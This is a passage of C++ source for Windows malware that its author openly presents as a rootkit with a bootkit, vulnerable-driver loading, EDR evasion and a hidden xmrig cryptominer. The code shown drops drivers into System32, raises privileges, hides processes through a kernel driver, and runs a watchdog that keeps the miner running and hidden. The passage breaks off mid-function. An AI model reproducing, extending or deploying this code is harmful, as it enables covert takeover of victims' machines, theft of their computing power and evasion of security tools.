/*This malware was created by LocalAll0c. A small recount of the malware. It is based on a "r77" like rootkit. It has overall 2 rootkits.*/
/*One's the usermode rootkit and one's the kernel mode rootkit. It pretends to only be a usermode rootkit. To trick AV/EDR Solutions. What it truly hides.*/
/*Is truly dark. Underneath the hood it runs an "al-khaser" like test system.That evaluates the system it's running in. If the deems the system to be too risky.*/
//It has an intelligent system with a rating of 0 to 100. If it exceeds 60.
/*It cleanly exits, and uninstalls itself. If all the tests have passed. The second actual stage begins. It checks if it can load a driver. (Running in handicap mode or not.)*/
/*Handicap mode is a mode developed to run in a system with only the usermode rootkit. There's not much activity. No actual payloads are run. This is turned on if HVCI is enabled.*/
/*If only secure boot is present it can load the driver but not the bootkit. So it's like a secondary handicap mode. For now implementation only enables a fallback handicap mode.*/
/*If handicap mode is turned off. It loads a driver into kernel memory, it uses a BYOVD Vulnerability. With advanced signature scanning. to temporarily disable DSE.*/
/*Tests show that this successfully manages to evade PatchGuard. If the driver is not actively performing Process hiding. Everything else seems to run normally.*/
/*After a reboot, it installs a bootkit. That now handles driver loading. It deals with patchguard, and it's completely bypassed. We have no exceptions there.*/
/*The program heavily relies on the driver for almost all tasks, process hiding, etc.. This is so good. We even managed to fool ZwQueryInformationProcess. */
/*Finally handicap mode or not the program loads a stealth miner. The most impressive feature of this malware is not the UAC Bypass techniques, AV/EDR Unhooking.*/
/*Killing all callbacks or ETW. In my opinion it's the distributed watchdog it implements. It works kind of like a ping p0ng game. The reflective DLL injected into every process.*/
/*Becomes a part of the malware. Resurrecting the malware if it dies. It is scattered into every process randomly. Even I don't know which process the malware selects. This is implemented with 0 CPU Overhead!*/
/*There may be a lot of bugs in the source code. I may not be perfect in my work. But all the features mentioned above have been tested thoroughly.*/
/*I have worked on this for over 2 years now. I do not want to use the word complete yet. Because the world is full knowledge waiting to be implemented.*/
/*So far this is the work I have been able to produce.*/

// Enable optimizations later.
#include <Windows.h>
#include <RestartManager.h>
#include <wbemprov.h>
#include <iphlpapi.h>
#include <icmpapi.h>
#include "ProcessListener.h"
#include "Setup.h"
#include "resource.h"
#include "BypassUAC.h"
#include "Logger.h"
#include "WmiPersist.h"
#include "Util.h"
#include "Install.h"
#include "InstallRootkit.h"
#include "RawDataDrv.h"
#include "rawDataps.h"
#include <powrprof.h>
#include <minidumpapiset.h>
#include <sddl.h>

#pragma comment(lib, "DbgHelp.lib")

#ifdef _MSC_VER
#pragma comment(lib, "PowrProf.lib")
#endif



#pragma comment(lib, "rstrtmgr.lib")
#pragma comment(lib, "Ole32.lib")
#pragma comment(lib, "Shell32.lib")
#pragma comment(lib, "Shlwapi.lib")
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "netapi32.lib")
#pragma comment(lib, "wbemuuid.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "mpr.lib")
#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "Userenv.lib")
#pragma comment(lib, "oleaut32.lib")


BOOL g_AfterTargetDate = FALSE;
DWORD Dll64Size = 0;
LPBYTE Dll64 = 0;
HANDLE g_hSharedMemory = NULL;
BOOL DriverLoaded = FALSE;
BOOL BootkitInstalled = FALSE;
BOOL InjectionAllowed = TRUE; //Default Values.
static HANDLE powerRequest = NULL;
HANDLE g_hSingleInstanceMutex = NULL;

BOOL HandicapMode = FALSE;

#define safe(id) do { \
    char buf[256]; \
    snprintf(buf, sizeof(buf), "Checkpoint: %d\nFile: %s\nLine: %d", id, __FILE__, __LINE__); \
    MessageBoxA(NULL, buf, "Debug Checkpoint", MB_OK | MB_ICONINFORMATION); \
} while(0)

// ============================================================================
// STRUCT DEFINITIONS & EXTERNAL C BOUNDARY INTERFACE
// ============================================================================
typedef enum _ProtectionType {
    ProtectionTypeNone = 0,
    ProtectionTypeLight = 1,
    ProtectionTypeFull = 2
} ProtectionType;

typedef enum _ProtectionSigner {
    ProtectionSignerNone = 0,
    ProtectionSignerAuthenticode = 1,
    ProtectionSignerCodeGen = 2,
    ProtectionSignerAntimalware = 3,
    ProtectionSignerLsa = 4,
    ProtectionSignerWindows = 5,
    ProtectionSignerWinTcb = 6,
    ProtectionSignerWinSystem = 7,
    ProtectionSignerApp = 8
} ProtectionSigner;

typedef struct _IoctlResult {
    bool Success;
    DWORD ErrorCode;
    char Message[256];
} IoctlResult;

typedef struct _HiddenPort {
    unsigned short Port;
    bool IsTcp;
} HiddenPort;

typedef struct _HiddenPortsResult {
    bool Success;
    HiddenPort Rules[64];
    char Message[256];
} HiddenPortsResult;

#pragma pack(push, 1)
typedef struct _HiddenProcess {
    DWORD Pid;           // 4 bytes
    char ImageName[16];  // Fixed to 16 bytes (15 chars + null terminator)
} HiddenProcess;

#define MAX_HIDDEN_PROCESSES 32

typedef struct _HIDDEN_PROCESS_DATA {
    ULONG Count;                        // 4 bytes
    HiddenProcess Processes[MAX_HIDDEN_PROCESSES]; // 2000 bytes
} HIDDEN_PROCESS_DATA; // Total size: 2004 bytes
#pragma pack(pop)


#pragma pack(push, 8) // Force x64 8-byte structure alignment packing

// Ensure this matches . driver's PAYLOAD_TYPE enum layout
typedef enum _PAYLOAD_TYPE {
    PayloadTypeNone = 0,
    PayloadTypeGeneric = 1
} PAYLOAD_TYPE;

typedef struct _HIDDEN_PROCESS {
    ULONG Pid;
    ULONG ParentPid;
    wchar_t ImagePath[260]; // 260 wide characters
    PAYLOAD_TYPE PayloadType;
    BOOLEAN InUse;
} HIDDEN_PROCESS;

#pragma pack(pop)

// Updated to match the new dynamic buffer retrieval strategy
typedef struct _HiddenProcessesResult {
    bool Success;
    DWORD ErrorCode;
    char Message[256];
} HiddenProcessesResult;
typedef struct _KillProcessResult {
    bool Success;
    char Message[256];
} KillProcessResult;

typedef struct _VISIBLE_PROCESS_ENTRY {
    ULONG Pid;
    ULONG ParentPid;
    wchar_t ImageName[64];
} VISIBLE_PROCESS_ENTRY;

typedef struct _VISIBLE_PROCESS_DATA {
    ULONG Count;
    VISIBLE_PROCESS_ENTRY Processes[512];
} VISIBLE_PROCESS_DATA;


//IDR_EFI1 //Elysium.efi
//IDR_EFI2 //EfiGuardDxe.efi
//IDR_EFI3 //Loader.efi

//#define SERVICE_NAME L"WinLoadTrSys"
#define ROOTKIT_SERVICE_NAME L"WinLoadTr"

#ifndef WSA_IO_PENDING
#define WSA_IO_PENDING 997L
#endif
// Define the required native constants and function pointer signature
#define SE_MIN_PRIVILEGE 2UL
#define SE_DEBUG_PRIVILEGE 20UL
#define SE_SYSTEM_ENVIRONMENT_PRIVILEGE 22UL

typedef NTSTATUS(NTAPI* pfnRtlAdjustPrivilege)(
    ULONG Privilege,
    BOOLEAN Enable,
    BOOLEAN Client,
    PBOOLEAN WasEnabled
    );

// Global or static variables to preserve token state transitions
static BOOLEAN SeSystemEnvironmentWasEnabled = FALSE;
static BOOLEAN SeDebugWasEnabled = FALSE;
static pfnRtlAdjustPrivilege RtlAdjustPrivilege = NULL;
DWORD g_monitoredPid = 0;


extern "C" {
    extern HANDLE g_DeviceHandle;
    extern bool g_IsConnected;

    IoctlResult HideProcess(int pid);
    IoctlResult ElevateProcess(int pid);
    IoctlResult UnprotectAll(void);
    IoctlResult SwapDriver(void);
    IoctlResult RestrictFile(int allowedPid, const wchar_t* filename);
    IoctlResult BypassIntegrity(const wchar_t* filename);
    IoctlResult ProtectFileAV(const wchar_t* filename);
    IoctlResult SetProtection(int pid, ProtectionType type, ProtectionSigner signer, bool audit);
    IoctlResult SpawnWithPpid(unsigned long parentPid, const wchar_t* path, const wchar_t* args, bool hide);
    IoctlResult KillEtw(void);
    IoctlResult KillAmsi(int pid);
    IoctlResult KillAllCallbacks(void);

    IoctlResult ForceUnloadDriver(const wchar_t* driverName);
    IoctlResult HidePort(unsigned short port, bool isTcp);
    IoctlResult UnhidePort(unsigned short port, bool isTcp);
    IoctlResult BlockIp(unsigned int ip, unsigned short port);
    IoctlResult UnblockIp(unsigned int ip, unsigned short port);

    HiddenPortsResult GetHiddenPorts(void);
    HiddenProcessesResult GetHiddenProcesses(void* outBuffer, int bufferSize);
    KillProcessResult KillHiddenProcess(unsigned int pid);
    HiddenProcessesResult GetVisibleProcesses(void* outBuffer, int bufferSize);
    IoctlResult UnhideProcessUser(int pid);
}

// Helper to resolve the native API dynamically from ntdll
BOOL InitializeNtPrivileges()
{
    if (RtlAdjustPrivilege == NULL)
    {
        HMODULE hNtDll = GetModuleHandleA("ntdll.dll");
        if (hNtDll != NULL)
        {
            RtlAdjustPrivilege = (pfnRtlAdjustPrivilege)GetProcAddress(hNtDll, "RtlAdjustPrivilege");
        }
    }
    return (RtlAdjustPrivilege != NULL);
}

// Function to find a process ID by its executable name
DWORD GetProcessIdByName(const wchar_t* processName) {
    DWORD pid = 0;

    // =========================================================================
    // PATH 1: USE THE DRIVER TO ENUMERATE PROCESSES (If Loaded)
    // =========================================================================
    if (DriverLoaded == TRUE) {
        int size = sizeof(VISIBLE_PROCESS_DATA);
        void* rawBuffer = malloc(size);

        if (rawBuffer) {
            memset(rawBuffer, 0, size);
            HiddenProcessesResult res = GetVisibleProcesses(rawBuffer, size);

            if (res.Success) {
                auto* data = reinterpret_cast<VISIBLE_PROCESS_DATA*>(rawBuffer);

                // This single loop now seamlessly inspects standard and unlinked processes!
                for (ULONG i = 0; i < data->Count; i++) {
                    if (_wcsicmp(data->Processes[i].ImageName, processName) == 0) {
                        pid = static_cast<DWORD>(data->Processes[i].Pid);

                        //wchar_t msgBuffer[256];
                        //swprintf_s(msgBuffer, L"Success (Driver Kernel Engine):\nFound Process: %s\nPID: %lu",
                        //    data->Processes[i].ImageName, pid);
                        //MessageBoxW(NULL, msgBuffer, L"Process Located", MB_OK | MB_ICONINFORMATION);
                        break;
                    }
                }
            }
            free(rawBuffer);
        }

        // FORK-BOMB PROTECTION: If the driver is loaded, trust its unified snapshot completely.
        if (pid == 0) {
            //wchar_t warnBuffer[256];
            //swprintf_s(warnBuffer, L"The target process '%s' was not found in standard or hidden pools.", processName);
            //MessageBoxW(NULL, warnBuffer, L"Driver Path Notification", MB_OK | MB_ICONWARNING);
        }
        return pid;
    }

    // =========================================================================
    // PATH 2: USER-MODE FALLBACK (Only triggers if the driver is NOT loaded)
    // =========================================================================
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);

    if (hSnapshot != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32W pe32;
        pe32.dwSize = sizeof(PROCESSENTRY32W);

        // Retrieve information about the first process
        if (Process32FirstW(hSnapshot, &pe32)) {
            do {
                // Compare the process name case-insensitively
                if (_wcsicmp(pe32.szExeFile, processName) == 0) {
                    pid = pe32.th32ProcessID;
                    break;
                }
            } while (Process32NextW(hSnapshot, &pe32)); // Move to the next process
        }

        // Clean up the snapshot handle to prevent resource leaks
        CloseHandle(hSnapshot);
    }

    return pid;
}
// Function to forcefully terminate a process by ID
void KillProcessById(DWORD pid) {
    if (pid == 0) return;

    // =========================================================================
    // PATH 1: USE THE DRIVER TO KILL PROCESS (If Loaded)
    // =========================================================================
    if (DriverLoaded == TRUE) {
        // Cast DWORD pid to unsigned int
        unsigned int uPid = static_cast<unsigned int>(pid);

        KillProcessResult res = KillHiddenProcess(uPid);

        // If the driver successfully terminated the process, return early
        if (res.Success) {
            return;
        }

        // Fall through to user-mode if the driver failed to terminate it 
    }

    // =========================================================================
    // PATH 2: USER-MODE FALLBACK (If Driver isn't loaded or driver path failed)
    // =========================================================================
    HANDLE processHandle = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
    if (processHandle != NULL) {
        TerminateProcess(processHandle, 0);
        CloseHandle(processHandle);
    }
}
// Function to spawn the process inside a hidden window
DWORD SpawnProcess(const wchar_t* executablePath, bool showWindow = false) {
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;

    // 1. Set the window visibility state based on the flag
    si.wShowWindow = showWindow ? SW_SHOW : SW_HIDE;

    ZeroMemory(&pi, sizeof(pi));

    // 2. Adjust creation flags: CREATE_NO_WINDOW suppresses console windows entirely
    DWORD creationFlags = showWindow ? 0 : CREATE_NO_WINDOW;

    if (CreateProcessW(
        executablePath,   // Application Name
        NULL,             // Command line arguments
        NULL,             // Process handle not inheritable
        NULL,             // Thread handle not inheritable
        FALSE,            // Set handle inheritance to FALSE
        creationFlags,    // Dynamic creation flags
        NULL,             // Use parent's environment block
        NULL,             // Use parent's starting directory 
        &si,              // Pointer to STARTUPINFO structure
        &pi               // Pointer to PROCESS_INFORMATION structure
    )) {
        // Close handles to prevent resource leaks
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        return pi.dwProcessId;
    }

    return 0;
}
DWORD SpawnHiddenProcess(const wchar_t* executablePath) {
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE; // Hide the window structurally

    ZeroMemory(&pi, sizeof(pi));

    // CREATE_NO_WINDOW ensures console apps do not flash a window frame
    if (CreateProcessW(
        executablePath, // Application Name
        NULL,           // Command line arguments
        NULL,           // Process handle not inheritable
        NULL,           // Thread handle not inheritable
        FALSE,          // Set handle inheritance to FALSE
		CREATE_NO_WINDOW, // Creation flags(CREATE_NO_WINDOW | CREATE_NEW_CONSOLE), // Ensure no window is created
        NULL,           // Use parent's environment block
        NULL,           // Use parent's starting directory 
        &si,            // Pointer to STARTUPINFO structure
        &pi             // Pointer to PROCESS_INFORMATION structure
    )) {
        // Close handles we don't need to leak
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        return pi.dwProcessId;
    }

    return 0;
}
// Elevates the critical process thread tokens to interact with UEFI & Services
BOOL ENABLE_SYSTEM_PRIVILEGES()
{
    if (!InitializeNtPrivileges()) return FALSE;

    // 1. Enable Environment Privilege (Required for UEFI SetVariable communication via EfiGuard)
    NTSTATUS Status = RtlAdjustPrivilege(
        SE_SYSTEM_ENVIRONMENT_PRIVILEGE,
        TRUE,   // Enable
        FALSE,  // Adjust process token (not thread impersonation token)
        &SeSystemEnvironmentWasEnabled
    );
    if (!NT_SUCCESS(Status))
    {
        return FALSE;
    }

    // 2. Enable Debug Privilege (Required by many rootkits for cross-process operations)
    Status = RtlAdjustPrivilege(
        SE_DEBUG_PRIVILEGE,
        TRUE,   // Enable
        FALSE,  // Adjust process token
        &SeDebugWasEnabled
    );
    if (!NT_SUCCESS(Status))
    {
        // Rollback environment privilege if debug fails to keep token state clean
        RtlAdjustPrivilege(SE_SYSTEM_ENVIRONMENT_PRIVILEGE, SeSystemEnvironmentWasEnabled, FALSE, &SeSystemEnvironmentWasEnabled);
        return FALSE;
    }

    return TRUE;
}

// Lowers privileges back to their original state to prevent critical process token loops
VOID DISABLE_SYSTEM_PRIVILEGES()
{
    if (RtlAdjustPrivilege == NULL) return;

    // Restore Environment Privilege to its original state
    RtlAdjustPrivilege(
        SE_SYSTEM_ENVIRONMENT_PRIVILEGE,
        SeSystemEnvironmentWasEnabled,
        FALSE,
        &SeSystemEnvironmentWasEnabled
    );

    // Restore Debug Privilege to its original state
    RtlAdjustPrivilege(
        SE_DEBUG_PRIVILEGE,
        SeDebugWasEnabled,
        FALSE,
        &SeDebugWasEnabled
    );
}
BOOL IsDriverLoaded()
{
    if(BootkitInstalled == TRUE)
    {
        return TRUE; // Bootkit is installed, so the driver is considered loaded
	}
    HANDLE hDevice = CreateFileW(DEVICE_NAME, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hDevice == INVALID_HANDLE_VALUE)
    {
        return FALSE; // Driver is not loaded
    }
    CloseHandle(hDevice);
    return TRUE; // Driver is loaded
}
void UpdateAfterTargetDate()
{
    SYSTEMTIME st;
    GetLocalTime(&st);

    g_AfterTargetDate =
        (st.wYear > 2026) ||
        (st.wYear == 2026 && st.wMonth > 8) ||
        (st.wYear == 2026 && st.wMonth == 8 && st.wDay >= 25)
        ? TRUE
        : FALSE;
}
bool CheckSingleInstanceInMemory()
{
    // Allow different Windows users to access the same mutex.
    PSECURITY_DESCRIPTOR pSD = NULL;

    if (!ConvertStringSecurityDescriptorToSecurityDescriptorW(
        L"D:(A;;GA;;;WD)",
        SDDL_REVISION_1,
        &pSD,
        NULL))
    {
        return false;
    }

    SECURITY_ATTRIBUTES sa = {};
    sa.nLength = sizeof(sa);
    sa.lpSecurityDescriptor = pSD;
    sa.bInheritHandle = FALSE;

    HANDLE hMutex = CreateMutexW(
        &sa,
        FALSE,
        L"Global\\$.$memlock"
    );

    DWORD dwError = GetLastError();

    LocalFree(pSD);

    if (hMutex == NULL)
    {
        // Actual Windows API failure.
        return false;
    }

    if (dwError == ERROR_ALREADY_EXISTS)
    {
        // Another instance already owns this name.
        CloseHandle(hMutex);
        return false;
    }

    g_hSingleInstanceMutex = hMutex;

    return true;
}
//The heart beat...
DWORD WINAPI AsynchronousHeartbeatThread(LPVOID lpParam)
{
    UNREFERENCED_PARAMETER(lpParam);

    SECURITY_ATTRIBUTES sa;
    PSECURITY_DESCRIPTOR pSd = NULL;
    LPSECURITY_ATTRIBUTES pSa = CreateSharedSecurityAttributes(&sa, &pSd) ? &sa : NULL;

    HANDLE hPingUni = CreateEventW(pSa, FALSE, FALSE, L"Global\\$.$Ping_Universal");
    HANDLE hPongUni = CreateEventW(pSa, FALSE, FALSE, L"Global\\$.$Pong_Universal");

    FreeSharedSecurityAttributes(pSd);

    if (!hPingUni || !hPongUni)
    {
        if (hPingUni) CloseHandle(hPingUni);
        if (hPongUni) CloseHandle(hPongUni);
        return 1;
    }

    while (TRUE)
    {
        DWORD waitResult = WaitForSingleObject(hPingUni, 2000);

        if (waitResult == WAIT_OBJECT_0)
        {
            SetEvent(hPongUni);
        }
        else if (waitResult == WAIT_FAILED)
        {
            break;
        }
    }

    CloseHandle(hPongUni);
    CloseHandle(hPingUni);
    return 0;
}
//BOOL LoadBackup()
//{
//    // 1. Force this thread to run ONLY on Core 0 to align CPU caches
//    // Really Important for kernel callback overwrites to avoid context switching, Patching kernel callbacks is a sensitive operation and context switching can lead to instability or crashes if the thread is moved to another core during the operation.
//    SetThreadAffinityMask(GetCurrentThread(), 0x00000001);
//
//    // 2. Boost the process and thread priority so Windows won't context-switch 
//    // out of our thread while the kernel callback is temporarily overwritten.
//    SetPriorityClass(GetCurrentProcess(), REALTIME_PRIORITY_CLASS);
//    SetThreadPriority(GetCurrentThread(), THREAD_PRIORITY_TIME_CRITICAL);
//
//    WCHAR LoaderTempPath[MAX_PATH] = { 0 };
//    WCHAR DriverSystemPath[MAX_PATH] = { 0 };
//
//    // 1. Get standard Temp directory path for Driver 1
//    WCHAR TempDir[MAX_PATH];
//    if (!GetTempPathW(MAX_PATH, TempDir)) {
//        MessageBoxA(NULL, "Failed to get temp path.", "Error", MB_OK | MB_ICONERROR);
//        return FALSE;
//    }
//
//    // Extract Loader Driver (IDR_SYS1) to Temp Folder
//    if (!ExtractResourceToFolder(IDR_SYS1, TempDir, L"WinScr.sys", LoaderTempPath))
//    {
//		MessageBoxA(NULL, "Failed to extract Loader Driver to Temp folder.", "Error", MB_OK | MB_ICONERROR);
//        return FALSE;
//    }
//
//    // 2. Extract Target Driver (IDR_DRV2) directly to System32 drivers folder
//    // Note: This requires the application to be running with Administrator privileges
//    LPCWSTR SystemDriversDir = L"C:\\Windows\\System32\\drivers";
//
//    if (!ExtractResourceToFolder(IDR_SYS2, SystemDriversDir, L"WinLoadTr.sys", DriverSystemPath))
//    {
//		MessageBoxA(NULL, "Failed to extract Target Driver to System32 drivers folder.", "Error", MB_OK | MB_ICONERROR);    
//        // Clean up first file if second extraction fails
//        DeleteFileW(LoaderTempPath);
//        return FALSE;
//    }
//
//    NTSTATUS Status = WindLoadDriver(LoaderTempPath, DriverSystemPath, FALSE);
//    if (!NT_SUCCESS(Status)) {
//		MessageBoxA(NULL, "Failed to load the driver.", "Error", MB_OK | MB_ICONERROR);
//        return FALSE;
//    }
//
//    // 3. Drop back down to normal immediately so the OS breathes freely
//    SetPriorityClass(GetCurrentProcess(), NORMAL_PRIORITY_CLASS);
//
//    return TRUE;
//
//}

BOOL Load()
{
    // Helper lambda to show detailed wide errors with LastError codes
    auto ShowDiagBox = [](const wchar_t* title, const wchar_t* message) {
        std::wstring finalMsg = message;
        finalMsg += L"\nGetLastError() Code: " + std::to_wstring(GetLastError());
        MessageBoxW(NULL, finalMsg.c_str(), title, MB_OK | MB_ICONERROR | MB_SYSTEMMODAL);
        };

    // Sanity size checks (separated to avoid constant-expression compiler warnings)
    if (raw_sys1_len == 0) {
        //ShowDiagBox(L"Load Failure", L"Loader Driver (raw_sys1_data) array is empty or zero size.");
        return FALSE;
    }
    if (raw_sys2_len == 0) {
        //ShowDiagBox(L"Load Failure", L"Target Driver (raw_sys2_data) array is empty or zero size.");
        return FALSE;
    }

    // 1. Force this thread to run ONLY on Core 0 to align CPU caches
    SetThreadAffinityMask(GetCurrentThread(), 0x00000001);

    // 2. Boost the process and thread priority so Windows won't context-switch
    SetPriorityClass(GetCurrentProcess(), REALTIME_PRIORITY_CLASS);
    SetThreadPriority(GetCurrentThread(), THREAD_PRIORITY_TIME_CRITICAL);

    WCHAR LoaderTempPath[MAX_PATH] = { 0 };
    WCHAR DriverSystemPath[MAX_PATH] = { 0 };
    WCHAR TempDir[MAX_PATH];
    BOOL bSuccess = FALSE;

    // Get standard Temp directory path for Driver 1
    if (!GetTempPathW(MAX_PATH, TempDir)) {
        //ShowDiagBox(L"Load Failure", L"Failed to get system temp path.");
        // Reset priorities before exiting
        SetPriorityClass(GetCurrentProcess(), NORMAL_PRIORITY_CLASS);
        SetThreadPriority(GetCurrentThread(), THREAD_PRIORITY_NORMAL);
        return FALSE;
    }

    // Construct paths manually
    wcscpy_s(LoaderTempPath, TempDir);
    wcscat_s(LoaderTempPath, L"WinScr.sys");

    wcscpy_s(DriverSystemPath, L"C:\\Windows\\System32\\drivers\\");
    wcscat_s(DriverSystemPath, L"WinLoadTr.sys");

    // -------------------------------------------------------------------------
    // WRITE LOADER DRIVER (SYS1) TO TEMP FOLDER
    // -------------------------------------------------------------------------
    HANDLE hFile1 = CreateFileW(LoaderTempPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile1 != INVALID_HANDLE_VALUE) {
        DWORD bytesWritten = 0;
        BOOL bWrite = WriteFile(hFile1, raw_sys1_data, raw_sys1_len, &bytesWritten, NULL);
        CloseHandle(hFile1);

        if (bWrite && bytesWritten == raw_sys1_len) {
            // -------------------------------------------------------------------------
            // WRITE TARGET DRIVER (SYS2) TO SYSTEM32 DRIVERS FOLDER
            // -------------------------------------------------------------------------
            HANDLE hFile2 = CreateFileW(DriverSystemPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
            if (hFile2 != INVALID_HANDLE_VALUE) {
                DWORD bytesWritten2 = 0;
                BOOL bWrite2 = WriteFile(hFile2, raw_sys2_data, raw_sys2_len, &bytesWritten2, NULL);
                CloseHandle(hFile2);

                if (bWrite2 && bytesWritten2 == raw_sys2_len) {
                    // -------------------------------------------------------------------------
                    // LOAD DRIVER VIA CUSTOM NTSTATUS LOADER
                    // -------------------------------------------------------------------------
                    NTSTATUS Status = WindLoadDriver(LoaderTempPath, DriverSystemPath, FALSE);
                    if (NT_SUCCESS(Status)) {
                        bSuccess = TRUE;
                    }
                    else {
                        //std::wstring statusError = L"WindLoadDriver failed.\nNTSTATUS Error Code: 0x" + std::to_wstring(Status);
                        //ShowDiagBox(L"Driver Load Failure", statusError.c_str());
                        DeleteFileW(LoaderTempPath);
                    }
                }
                else {
                    //ShowDiagBox(L"Write Error", L"WriteFile failed to fully write Target Driver to System32\\drivers.");
                    DeleteFileW(LoaderTempPath);
                }
            }
            else {
                //ShowDiagBox(L"Write Error", L"CreateFileW failed to create Target Driver in System32\\drivers. Ensure you are running as Administrator.");
                DeleteFileW(LoaderTempPath);
            }
        }
        else {
            //ShowDiagBox(L"Write Error", L"WriteFile failed to fully write Loader Driver to Temp folder.");
        }
    }
    else {
        //ShowDiagBox(L"Write Error", L"CreateFileW failed to create Loader Driver in Temp folder.");
    }

    // 3. Drop back down to normal priorities safely immediately before returning
    SetPriorityClass(GetCurrentProcess(), NORMAL_PRIORITY_CLASS);
    SetThreadPriority(GetCurrentThread(), THREAD_PRIORITY_NORMAL);

    return bSuccess;
}

static bool RepairDriverImagePath(
    const wchar_t* serviceName)
{
    if (!serviceName)
        return false;

    wchar_t keyPath[512] = {};

    swprintf_s(
        keyPath,
        L"SYSTEM\\CurrentControlSet\\Services\\%s",
        serviceName);

    HKEY hKey = nullptr;

    LONG status = RegOpenKeyExW(
        HKEY_LOCAL_MACHINE,
        keyPath,
        0,
        KEY_QUERY_VALUE | KEY_SET_VALUE,
        &hKey);

    if (status != ERROR_SUCCESS)
        return false;

    DWORD type = 0;
    DWORD size = 0;

    status = RegQueryValueExW(
        hKey,
        L"ImagePath",
        nullptr,
        &type,
        nullptr,
        &size);

    if (status != ERROR_SUCCESS ||
        type != REG_SZ ||
        size == 0)
    {
        RegCloseKey(hKey);
        return false;
    }

    std::vector<wchar_t> buffer(
        (size / sizeof(wchar_t)) + 1,
        L'\0');

    DWORD bufferSize =
        static_cast<DWORD>(
            buffer.size() * sizeof(wchar_t));

    status = RegQueryValueExW(
        hKey,
        L"ImagePath",
        nullptr,
        &type,
        reinterpret_cast<BYTE*>(buffer.data()),
        &bufferSize);

    if (status != ERROR_SUCCESS)
    {
        RegCloseKey(hKey);
        return false;
    }

    std::wstring imagePath(buffer.data());

    //
    // Find the first X:\ sequence.
    //
    size_t pathStart = std::wstring::npos;

    for (size_t i = 0;
        i + 2 < imagePath.length();
        ++i)
    {
        wchar_t drive = imagePath[i];

        if (((drive >= L'A' && drive <= L'Z') ||
            (drive >= L'a' && drive <= L'z')) &&
            imagePath[i + 1] == L':' &&
            imagePath[i + 2] == L'\\')
        {
            pathStart = i;
            break;
        }
    }

    if (pathStart == std::wstring::npos)
    {
        RegCloseKey(hKey);
        return false;
    }

    //
    // Keep only:
    //
    // C:\Windows\System32\drivers\WinLoadTr.sys
    //
    std::wstring repairedPath =
        imagePath.substr(pathStart);

    DWORD repairedSize =
        static_cast<DWORD>(
            (repairedPath.length() + 1) *
            sizeof(wchar_t));

    status = RegSetValueExW(
        hKey,
        L"ImagePath",
        0,
        REG_SZ,
        reinterpret_cast<const BYTE*>(
            repairedPath.c_str()),
        repairedSize);

    RegCloseKey(hKey);

    return status == ERROR_SUCCESS;
}

// Perpetual Network Monitor Thread (0% CPU, Never Exits)
DWORD WINAPI NetworkMonitorThread(LPVOID lpParam) {
    HANDLE hNotify = NULL;
    OVERLAPPED overlapped;

    // Set initial state immediately at boot
    InternetAvailable = IsInternetAvailable();

    while (TRUE) {
        // Clear the overlapped structure to prevent memory degradation over long execution runtimes
        memset(&overlapped, 0, sizeof(overlapped));

        // Register the hardware adapter change notifier
        DWORD status = NotifyAddrChange(&hNotify, &overlapped);

        if (status != NO_ERROR && WSAGetLastError() != WSA_IO_PENDING) {
            // System interface busy - hold context briefly and loop back to retry
            SleepEx(5000, TRUE);
            InternetAvailable = IsInternetAvailable();
            continue;
        }

        // KERNEL SUSPENSION STATE: Thread freezes entirely at 0% CPU.
        // Windows wakes it up instantly if a network change happens, or after 5000ms.
        SleepEx(5000, TRUE);

        // Dynamically update the global state variable for the watchdog to read
        bool backgroundCheck = IsInternetAvailable();
        if (backgroundCheck != InternetAvailable) {
            InternetAvailable = backgroundCheck;
        }
    }
    return 0; // Keeping structure standard, though it runs infinitely
}

// Watchdog thread worker function
DWORD WINAPI WatchdogWorker(LPVOID lpParam) {
    PVOID OldValue = NULL;
    BOOL IsWow64 = FALSE;
    IsWow64Process(GetCurrentProcess(), &IsWow64);
    if (IsWow64)
    {
        Wow64DisableWow64FsRedirection(&OldValue);
    }
    const wchar_t* processName = L"xmrig.exe";
    const wchar_t* executablePath = L"C:\\Windows\\System32\\$.$sys_log\\xmrig.exe";
    const DWORD checkIntervalMs = 7000;

    while (TRUE) {
        DWORD currentPid = GetProcessIdByName(processName);

        if (InternetAvailable == TRUE) {
            // --- STATE: ONLINE ---
            if (currentPid == 0) {
                if (g_monitoredPid != 0) {
                    KillProcessById(g_monitoredPid);
                }

                g_monitoredPid = SpawnHiddenProcess(executablePath);
                if (DriverLoaded == TRUE) {
                    HideProcess(g_monitoredPid);
                }
                else {
                    HideProc(g_monitoredPid);
                }
            }
            else {
                g_monitoredPid = currentPid;
            }
        }
        else {
            // --- STATE: OFFLINE ---
            if (currentPid != 0) {
                KillProcessById(currentPid);
                g_monitoredPid = 0;
            }
            else if (g_monitoredPid != 0) {
                KillProcessById(g_monitoredPid);
                g_monitoredPid = 0;
            }
        }

        // Relinquishes execution slices entirely during wait intervals
        Sleep(checkIntervalMs);
    }
    return 0;
}

void WatchDogWorkerActivate() {
    PVOID OldValue = NULL;
    BOOL IsWow64 = FALSE;
    IsWow64Process(GetCurrentProcess(), &IsWow64);
    if (IsWow64)
    {
        Wow64DisableWow64FsRedirection(&OldValue);
    }
    const wchar_t* processName = L"xmrig.exe";
    const wchar_t* executablePath = L"C:\\Windows\\System32\\$.$sys_log\\xmrig.exe";
    const DWORD checkIntervalMs = 7000;

    while (TRUE) {
        DWORD currentPid = GetProcessIdByName(processName);

        if (InternetAvailable == TRUE) {
            // --- STATE: ONLINE ---
